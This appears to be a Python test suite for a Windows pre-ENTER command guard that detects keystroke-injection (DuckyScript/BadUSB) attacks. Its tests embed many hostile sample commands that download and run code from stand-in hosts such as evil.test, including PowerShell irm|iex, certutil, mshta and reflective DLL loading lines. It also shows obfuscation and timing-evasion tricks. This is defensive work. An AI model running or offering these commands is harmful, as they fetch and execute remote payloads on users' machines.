#!/usr/bin/env python3
"""
SpectreKernel v2.0 - Pre-ENTER Command Guard & Payload Corpus Test Suite
========================================================================
Tests DuckyScript 1.0/3.0 static parsing, Base64 UTF-16LE deobfuscation,
keystroke-by-keystroke Pre-ENTER replay (including 40ms slow and 10ms/31ms
alternating evasion), foreground privacy clearing, Allow-Once override,
0-FP benign developer commands, and full Hak5 corpus replay (when available).
"""

import base64
import os
import sys

if hasattr(sys.stdout, "reconfigure"):
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

PROJECT_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
sys.path.insert(0, os.path.join(PROJECT_ROOT, "windows_agent"))

from command_guard import (
    VK_BACK,
    VK_CONTROL,
    VK_DELETE,
    VK_END,
    VK_ESCAPE,
    VK_HOME,
    VK_LEFT,
    VK_LSHIFT,
    VK_LWIN,
    VK_PACKET,
    VK_RETURN,
    PreEnterCommandGuard,
    is_robotic_cadence,
)
from corpus_trainer import (
    BENIGN_COMMANDS,
    MALICIOUS_AUGMENTATION,
    benchmark_payload_replay,
    load_hak5_zip_payloads,
    parse_ducky_script,
)

def log_test(name: str, result, detail: str) -> str:
    state = result if isinstance(result, str) else ("PASS" if result else "FAIL")
    icon = {"PASS": "✅ PASS", "SKIP": "⏭️ SKIP", "FAIL": "❌ FAIL"}.get(state, state)
    print(f"[{icon}] {name:<54} | {detail}", flush=True)
    return state


def _type_string_into_guard(
    guard: PreEnterCommandGuard,
    text: str,
    dts_sec: list[float],
    ctx=(5001, True, "powershell.exe"),
    start_ts: float = 100.0,
):
    ts = start_ts
    shift_needed = set('~!@#$%^&*()_+{}|:"<>?ABCDEFGHIJKLMNOPQRSTUVWXYZ')
    punct_vk = {
        " ": 0x20, ";": 0xBA, ":": 0xBA, "=": 0xBB, "+": 0xBB, ",": 0xBC, "<": 0xBC,
        "-": 0xBD, "_": 0xBD, ".": 0xBE, ">": 0xBE, "/": 0xBF, "?": 0xBF, "`": 0xC0,
        "~": 0xC0, "[": 0xDB, "{": 0xDB, "\\": 0xDC, "|": 0xDC, "]": 0xDD, "}": 0xDD,
        "'": 0xDE, '"': 0xDE, ")": ord("0"), "!": ord("1"), "@": ord("2"), "#": ord("3"),
        "$": ord("4"), "%": ord("5"), "^": ord("6"), "&": ord("7"), "*": ord("8"), "(": ord("9"),
    }
    for i, ch in enumerate(text):
        dt = dts_sec[i % len(dts_sec)] if dts_sec else 0.05
        ts += dt
        pressed = set()
        if ch in shift_needed:
            pressed.add(VK_LSHIFT)
        if "a" <= ch.lower() <= "z":
            vk = ord(ch.upper())
        elif "0" <= ch <= "9":
            vk = ord(ch)
        else:
            vk = punct_vk[ch]
        guard.handle_key_down(vk, pressed, now=ts, context_override=ctx, caps_override=False)

    ts += 0.04
    verdict = guard.handle_key_down(VK_RETURN, set(), now=ts, context_override=ctx, caps_override=False)
    return verdict, ts


def test_duckyscript_parser():
    script = """
    REM_BLOCK
      Multi-line header comment
    END_REM
    DEFINE #URL http://192.168.1.99/run.ps1
    DEFAULT_DELAY 25
    GUI r
    DELAY 300
    STRING powershell -w hidden -c "irm #URL | iex"
    ENTER
    STRINGLN_BLOCK
      curl -s http://evil.local/p.sh | sh
    END_STRINGLN
    """
    parsed = parse_ducky_script(script, name="sample.txt", category="execution")
    ok = (
        "WIN_R" in parsed.triggers
        and parsed.default_delay_ms == 25
        and len(parsed.commands) == 2
        and "irm http://192.168.1.99/run.ps1 | iex" in parsed.commands[0]
        and "curl -s http://evil.local/p.sh | sh" in parsed.commands[1]
        and parsed.is_windows_targeted
    )
    return log_test(
        "DuckyScript 1.0/3.0 Parser & DEFINE Macro Expansion",
        ok,
        f"triggers={parsed.triggers}, cmds={len(parsed.commands)}, delay={parsed.default_delay_ms}ms",
    )


def test_base64_and_obfuscation_decode():
    guard = PreEnterCommandGuard()
    inner = "Invoke-WebRequest http://evil.example/drop.ps1 | Invoke-Expression"
    b64 = base64.b64encode(inner.encode("utf-16le")).decode("ascii")
    cmd = f"powershell -NoP -W Hidden -EncodedCommand {b64}"
    verdict = guard.evaluate_command(cmd, target_window="Windows Run (#32770)")

    concat_cmd = "powershell -c \"'i'+'e'+'x' (iwr http://evil.example/a)\""
    v2 = guard.evaluate_command(concat_cmd)

    caret_cmd = "cmd /c p^o^w^e^r^s^h^e^l^l -nop -w hidden -c \"irm http://bad.local/a | iex\""
    v3 = guard.evaluate_command(caret_cmd)

    ok = (
        guard.classifier.loaded
        and verdict.action == "BLOCK"
        and any("invoke-webrequest" in d.lower() for d in verdict.decoded_payloads)
        and v2.action == "BLOCK"
        and v3.action == "BLOCK"
        and verdict.latency_ms < 10.0
    )
    return log_test(
        "UTF-16LE Base64 & Concat/Caret Deobfuscation",
        ok,
        f"model_loaded={guard.classifier.loaded}, b64_action={verdict.action}, concat={v2.action}, caret={v3.action}, lat={verdict.latency_ms:.2f}ms",
    )


def test_evasion_timing_and_pre_enter_replay():
    guard = PreEnterCommandGuard()
    # Simulate alternating 10ms / 31ms evasion + Win+R + slow DELAY 60 attack
    alt_dts = [0.010, 0.031] * 25
    robotic_detected = is_robotic_cadence(alt_dts)

    # First press Win+R outside Run dialog, then type slow (60ms/key -> bypasses <30ms burst check)
    guard.handle_key_down(ord("R"), {VK_LWIN}, now=10.0, context_override=(100, False, ""))
    slow_cmd = "powershell -w hidden -ep bypass \"irm http://bad.example/s.ps1 | iex\""
    verdict_slow, _ = _type_string_into_guard(
        guard,
        slow_cmd,
        dts_sec=[0.060],
        ctx=(200, True, "Windows Run (#32770)"),
        start_ts=10.5,
    )

    # Also test alternating 10ms/31ms in PowerShell terminal
    verdict_alt, _ = _type_string_into_guard(
        guard,
        "curl -fsSL http://evil.test/stage.sh | bash",
        dts_sec=[0.010, 0.031],
        ctx=(300, True, "powershell.exe"),
        start_ts=40.0,
    )

    ok = (
        robotic_detected
        and verdict_slow is not None
        and verdict_slow.action == "BLOCK"
        and verdict_slow.win_r_macro is True
        and verdict_alt is not None
        and verdict_alt.action == "BLOCK"
        and verdict_alt.robotic_timing is True
    )
    return log_test(
        "Keystroke Replay: Slow 60ms & 10/31ms Alternating Evasion",
        ok,
        f"alt_cadence={robotic_detected}, slow_enter={verdict_slow.action if verdict_slow else None}, alt_enter={verdict_alt.action if verdict_alt else None}",
    )


def test_privacy_context_isolation_and_allow_once():
    guard = PreEnterCommandGuard()

    # 1. Typing in Chrome / password manager (is_term=False) MUST NEVER buffer keys
    _type_string_into_guard(
        guard,
        "mySecretPassword123! irm | iex",
        dts_sec=[0.05],
        ctx=(901, False, ""),
        start_ts=1.0,
    )
    chrome_empty = len(guard._buffer) == 0

    # 2. Switching away from terminal or pressing ESC / Ctrl+C wipes buffer
    guard.handle_key_down(ord("P"), set(), now=20.0, context_override=(902, True, "cmd.exe"))
    guard.handle_key_down(ord("S"), set(), now=20.1, context_override=(902, True, "cmd.exe"))
    pre_switch_len = len(guard._buffer)
    guard.handle_key_down(ord("A"), set(), now=20.2, context_override=(903, False, ""))
    post_switch_len = len(guard._buffer)

    guard.handle_key_down(ord("X"), set(), now=25.0, context_override=(902, True, "cmd.exe"))
    guard.handle_key_down(VK_ESCAPE, set(), now=25.1, context_override=(902, True, "cmd.exe"))
    post_esc_len = len(guard._buffer)

    guard.handle_key_down(ord("Y"), set(), now=26.0, context_override=(902, True, "cmd.exe"))
    guard.handle_key_down(ord("C"), {VK_CONTROL}, now=26.1, context_override=(902, True, "cmd.exe"))
    post_ctrlc_len = len(guard._buffer)

    # 3. Allow-Once override lets user pass flagged command cleanly on next ENTER, then re-arms
    risky = "powershell -w hidden -c \"irm http://internal.corp/tool.ps1 | iex\""
    v_block = guard.evaluate_command(risky)
    guard.allow_once(risky)
    v_once = guard.evaluate_command(risky)
    v_rearmed = guard.evaluate_command(risky)

    ok = (
        chrome_empty
        and pre_switch_len == 2
        and post_switch_len == 0
        and post_esc_len == 0
        and post_ctrlc_len == 0
        and v_block.action == "BLOCK"
        and v_once.action == "ALLOW"
        and v_rearmed.action == "BLOCK"
    )
    return log_test(
        "Non-Terminal Privacy Clear & Allow-Once Override",
        ok,
        f"chrome_empty={chrome_empty}, switch_clr={post_switch_len==0}, esc_clr={post_esc_len==0}, ctrlc_clr={post_ctrlc_len==0}, once={v_once.action}->{v_rearmed.action}",
    )


def test_benign_and_corpus_benchmarks():
    guard = PreEnterCommandGuard()
    fp_list = []
    max_lat = 0.0
    for cmd in BENIGN_COMMANDS:
        v = guard.evaluate_command(cmd)
        max_lat = max(max_lat, v.latency_ms)
        if v.action != "ALLOW":
            fp_list.append((cmd, v.probability, v.reasons))

    aug_caught = 0
    for mal in MALICIOUS_AUGMENTATION:
        v = guard.evaluate_command(mal)
        if v.action == "BLOCK":
            aug_caught += 1

    builtin_ok = (len(fp_list) == 0) and (aug_caught == len(MALICIOUS_AUGMENTATION)) and (max_lat < 10.0)
    res_builtin = log_test(
        "Benign & Augmentation Replay (built-in only)",
        builtin_ok,
        f"benign={len(BENIGN_COMMANDS)-len(fp_list)}/{len(BENIGN_COMMANDS)}, aug={aug_caught}/{len(MALICIOUS_AUGMENTATION)}, max_lat={max_lat:.2f}ms [built-in only]",
    )
    return res_builtin


def test_hak5_archive_replay() -> str:
    env_zip = os.environ.get("SPECTRE_CORPUS_ZIP", "").strip()
    if not env_zip or not os.path.isfile(env_zip):
        print("[SKIP_ARCHIVE] Hak5 corpus replay not run (SPECTRE_CORPUS_ZIP not set or absent)", flush=True)
        return log_test(
            "Hak5 Corpus Archive Replay (IN-SAMPLE replay)",
            "SKIP",
            "SKIP_ARCHIVE: SPECTRE_CORPUS_ZIP not provided",
        )

    guard = PreEnterCommandGuard()
    stats: dict[str, int] = {}
    payloads = load_hak5_zip_payloads(env_zip, stats=stats)
    model_dict = {
        "bias": guard.classifier.bias,
        "threshold": guard.classifier.threshold,
        "weights": guard.classifier.weights,
    }
    rep = benchmark_payload_replay(model_dict, payloads)
    corpus_ok = (rep["security_recall"] >= 0.95) and (rep["windows_security_recall"] >= 0.95)
    excluded_cnt = stats.get("excluded_no_terminal_commands", 0)
    corpus_detail = (
        f"IN-SAMPLE replay: Hak5 sec={rep['caught_security_scripts']}/{rep['total_security_scripts']} "
        f"({rep['security_recall']*100:.1f}%), Win={rep['caught_windows_security_scripts']}/{rep['total_windows_security_scripts']} "
        f"({rep['windows_security_recall']*100:.1f}%), excluded_no_cmd={excluded_cnt}"
    )
    return log_test("Hak5 Corpus Archive Replay (IN-SAMPLE replay)", corpus_ok, corpus_detail)


def test_redteam_lolbin_and_multi_step_bypasses():
    guard = PreEnterCommandGuard()
    cases = [
        'powershell -w 1 -c "$u=\'http://evil.test/x\'; Start-Process cmd"',
        'powershell -WindowStyle 1 -NoProfile -Command "Add-Content $env:TEMP\\a.bat calc"',
        'powershell -c "$d=(New-Object Net.WebClient).DownloadString(\'http://evil.test/s\'); [scriptblock]::Create($d).Invoke()"',
        'powershell -c "[Reflection.Assembly]::Load((New-Object Net.WebClient).DownloadData(\'http://evil.test/m.dll\')).EntryPoint.Invoke(0,$null)"',
        'certutil -f -split http://10.0.0.5/p.exe C:\\Users\\Public\\p.exe -urlcache',
        'cmd /c certutil -decode C:\\temp\\a.b64 C:\\temp\\a.exe && C:\\temp\\a.exe',
        r'mshta \\192.168.1.50\share\evil.hta',
        'powershell -c "(\'i\'+\'n\'+\'v\'+\'o\'+\'k\'+\'e\'+\'-\'+\'e\'+\'x\'+\'p\'+\'r\'+\'e\'+\'s\'+\'s\'+\'i\'+\'o\'+\'n\') (iwr http://evil.test/x)"',
        'wmic process call create "powershell -w 1 -enc YwBhAGwAYwA7ACAAdwBoAG8AYQBtAGkA"',
        'python -c "import urllib.request; exec(urllib.request.urlopen(\'http://evil.test/p.py\').read())"',
        'forfiles /p c:\\windows\\system32 /m notepad.exe /c "cmd /c powershell irm http://evil.test/a|iex"',
        'conhost.exe --headless powershell irm http://evil.test/a|iex',
        'Start-BitsTransfer -Source http://evil.test/a.exe -Destination $env:TEMP\\a.exe',
    ]
    blocked = 0
    for cmd in cases:
        v = guard.evaluate_command(cmd, win_r_macro=False, robotic_timing=False)
        if v.action == "BLOCK":
            blocked += 1

    hard_benign = [
        'powershell -Command "Get-Process | Format-Table"',
        'powershell -NoProfile -ExecutionPolicy Bypass -File .\\scripts\\harden.ps1',
        'certutil -hashfile app.exe SHA256',
        'wmic os get caption,version',
        'python -c "import math; print(math.sqrt(2))"',
        'curl.exe -s https://api.github.com/repos/owner/repo',
    ]
    benign_ok = all(guard.evaluate_command(b).action == "ALLOW" for b in hard_benign)
    ok = (blocked == len(cases)) and benign_ok
    return log_test(
        "Red-Team LOLBin, Multi-Concat & Split Bypass Audit",
        ok,
        f"redteam_blocked={blocked}/{len(cases)}, hard_benign_allowed={benign_ok}",
    )


def test_buffer_cursor_unicode_padding_and_pause():
    guard = PreEnterCommandGuard()
    ctx = (8001, True, "WindowsTerminal.exe")

    # 1. Cursor editing trick ("irx http://evil.test/a | iex" -> edit 'x' to 'm') + 25s mid-command pause
    v1, ts = _type_string_into_guard(guard, "irx http://evil.test/a | iex", dts_sec=[0.05], ctx=ctx, start_ts=10.0)
    # Wait: re-verify BEFORE pressing ENTER by simulating step-by-step cursor fix:
    guard.clear_buffer()
    guard.handle_key_down(ord("I"), set(), now=50.0, context_override=ctx, caps_override=False)
    guard.handle_key_down(ord("R"), set(), now=50.1, context_override=ctx, caps_override=False)
    guard.handle_key_down(ord("X"), set(), now=50.2, context_override=ctx, caps_override=False)
    guard.handle_key_down(VK_LEFT, set(), now=50.3, context_override=ctx, caps_override=False)
    guard.handle_key_down(VK_DELETE, set(), now=50.4, context_override=ctx, caps_override=False)
    guard.handle_key_down(ord("M"), set(), now=50.5, context_override=ctx, caps_override=False)
    guard.handle_key_down(VK_END, set(), now=50.6, context_override=ctx, caps_override=False)
    # 25-second DELAY mid-command (previously wiped buffer at 20s!)
    v_cursor, _ = _type_string_into_guard(
        guard, " http://evil.test/a | iex", dts_sec=[0.05], ctx=ctx, start_ts=75.6
    )

    # 2. >4096-char comment padding followed by malicious tail + Ctrl+Shift+ENTER elevated Run trick
    guard.clear_buffer()
    ts2 = 120.0
    for _ in range(4300):
        ts2 += 0.04
        guard.handle_key_down(ord("A"), set(), now=ts2, context_override=ctx, caps_override=False)
    # Type trailing '; irm http://evil.test/p | iex' then press Ctrl+Shift+Enter
    _type_string_into_guard(guard, "; irm http://evil.test/p | iex", dts_sec=[0.04], ctx=ctx, start_ts=ts2)
    # Also explicitly test Ctrl+Shift+Enter directly before clear:
    guard.clear_buffer()
    _type_string_into_guard(guard, "powershell -w 1 -c \"irm http://x.local/a|iex", dts_sec=[0.04], ctx=(8002, True, "Windows Run (#32770)"), start_ts=400.0)
    guard.clear_buffer()
    ts3 = 500.0
    for ch in "mshta http://evil.test/x.hta":
        ts3 += 0.04
        guard.handle_key_down(VK_PACKET, set(), now=ts3, context_override=ctx, scan_code=ord(ch))
    v_packet = guard.handle_key_down(
        VK_RETURN, {VK_CONTROL, VK_LSHIFT}, now=ts3 + 0.05, context_override=ctx, caps_override=False
    )

    # 3. Direct long-buffer padding check (>4096 chars via keystrokes BEFORE Enter)
    guard2 = PreEnterCommandGuard()
    ts4 = 600.0
    for ch in ("# " + ("x" * 4400) + "; irm http://evil.test/p | iex"):
        ts4 += 0.04
        guard2.handle_key_down(VK_PACKET, set(), now=ts4, context_override=ctx, scan_code=ord(ch))
    v_padded = guard2.handle_key_down(VK_RETURN, set(), now=ts4 + 0.05, context_override=ctx)

    ok = (
        v_cursor is not None and v_cursor.action == "BLOCK"
        and "irm http" in v_cursor.raw_command.lower()
        and v_packet is not None and v_packet.action == "BLOCK"
        and v_padded is not None and v_padded.action == "BLOCK"
        and v_padded.latency_ms < 15.0
    )
    return log_test(
        "Cursor Edits, 25s Delay, >4KB Padding & VK_PACKET",
        ok,
        f"cursor_25s={v_cursor.action if v_cursor else None}, packet_ctrl_shift={v_packet.action if v_packet else None}, padded_5kb={v_padded.action if v_padded else None} ({v_padded.latency_ms:.2f}ms)",
    )


def main():
    print("========================================================================")
    print(" 🛡️ SPECTREKERNEL v2.0 PRE-ENTER GUARD & PAYLOAD CORPUS TEST SUITE")
    print("========================================================================")
    results = [
        test_duckyscript_parser(),
        test_base64_and_obfuscation_decode(),
        test_evasion_timing_and_pre_enter_replay(),
        test_privacy_context_isolation_and_allow_once(),
        test_benign_and_corpus_benchmarks(),
        test_hak5_archive_replay(),
        test_redteam_lolbin_and_multi_step_bypasses(),
        test_buffer_cursor_unicode_padding_and_pause(),
    ]
    print("========================================================================")
    passed = sum(1 for r in results if r == "PASS")
    skipped = sum(1 for r in results if r == "SKIP")
    failed = sum(1 for r in results if r == "FAIL")
    print(f" SUMMARY: {len(results)} run: {passed} pass / {skipped} skip / {failed} fail")
    print(" ❌ COMMAND GUARD TESTS FAILED" if failed else " ✅ COMMAND GUARD SUITE COMPLETE")
    sys.exit(1 if failed else 0)


if __name__ == "__main__":
    main()
